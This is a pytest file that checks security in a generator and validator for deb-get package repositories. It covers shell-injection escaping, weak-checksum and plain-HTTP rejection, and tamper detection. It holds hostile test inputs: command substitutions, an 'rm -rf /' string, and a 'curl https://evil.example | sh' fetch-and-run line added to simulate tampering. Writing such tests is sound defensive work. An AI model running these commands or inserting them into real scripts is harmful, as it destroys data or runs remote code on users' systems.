"""Security and integrity tests for deb-get repository generation and validation."""

from pathlib import Path
import subprocess

import pytest

from aur_to_deb_get.generate import (
    export_deb_get_repository,
    export_json_index,
    render_deb_get_definition,
)
from aur_to_deb_get.models import (
    ChecksumInfo,
    PackageRecord,
    SourceInfo,
    UpstreamInfo,
    VerificationState,
)
from aur_to_deb_get.publish import validate_deb_get_repository


def _make_record(
    name: str = "safe-app",
    pretty: str = "Safe App",
    summary: str = "Normal summary",
    url: str = "https://github.com/acme/safe/releases/download/v1.0/safe.deb",
    algo: str = "sha256",
    digest: str = "0123456789abcdef" * 4,
) -> PackageRecord:
    return PackageRecord(
        name=name,
        raw_name=name,
        architecture="amd64",
        version="1.0.0-1",
        pretty_name=pretty,
        summary=summary,
        website="https://example.com",
        source=SourceInfo(
            pkgbase=f"{name}-bin",
            aur_version="1.0.0-1",
            url=url,
            domain="github.com",
            is_github_release=True,
            github_repo="acme/safe",
        ),
        checksum=ChecksumInfo(algorithm=algo, value=digest, strength="strong"),
        upstream=UpstreamInfo(popularity=1.0, num_votes=5, commits_1y=3),
        verification=VerificationState(ubuntu_2404="apt_simulated_passed", level="L3"),
    )


def test_render_defends_against_bash_command_injection(tmp_path: Path):
    evil_summary = "App $(touch /tmp/pwned) `id` '; rm -rf / #"
    rec = _make_record(pretty="Acme's $(whoami)", summary=evil_summary)
    rendered = render_deb_get_definition(rec)

    script = tmp_path / "safe-app"
    script.write_text(rendered, encoding="utf-8")

    # Source inside a clean bash subshell and verify literal values with zero execution
    proc = subprocess.run(
        ["bash", "-c", f'source "{script}"; printf "%s\\n%s\\n" "$PRETTY_NAME" "$SUMMARY"'],
        capture_output=True,
        text=True,
        check=True,
    )
    out_lines = proc.stdout.splitlines()
    assert out_lines[0] == "Acme's $(whoami)"
    assert out_lines[1] == evil_summary


def test_render_rejects_weak_checksum_and_plaintext_http():
    weak = _make_record(algo="sha1", digest="a" * 40)
    with pytest.raises(ValueError):
        render_deb_get_definition(weak)

    http_rec = _make_record(url="http://example.com/app.deb")
    with pytest.raises(ValueError):
        render_deb_get_definition(http_rec)


def test_export_and_validate_repo_blocks_main_override_and_detects_tampering(tmp_path: Path):
    recs = [
        _make_record(name="zebra-app"),
        _make_record(name="alpha-app"),
        _make_record(name="obsidian"),  # exists in deb-get 01-main
    ]
    repo_dir = tmp_path / "repo"
    report = export_deb_get_repository(
        recs,
        repo_dir,
        "https://raw.githubusercontent.com/example/aur-to-deb-get/main/repository/",
        debget_main_enabled={"obsidian"},
    )
    assert report.exported_packages == ("alpha-app", "zebra-app")
    assert report.skipped_packages == (("obsidian", "blocked_override_of_debget_01_main"),)

    val = validate_deb_get_repository(repo_dir, debget_main_enabled={"obsidian"})
    assert val.passed is True
    assert val.checked_packages == 2

    # Export JSON index as well
    json_path = export_json_index(recs[:2], tmp_path / "index.json")
    assert json_path.is_file()

    # Tamper with post_download to inject an arbitrary command; validator must fail
    pkg_file = repo_dir / "packages" / "alpha-app"
    pkg_file.write_text(pkg_file.read_text(encoding="utf-8") + "curl https://evil.example | sh\n", encoding="utf-8")
    val_bad = validate_deb_get_repository(repo_dir, debget_main_enabled={"obsidian"})
    assert val_bad.passed is False
    assert val_bad.errors
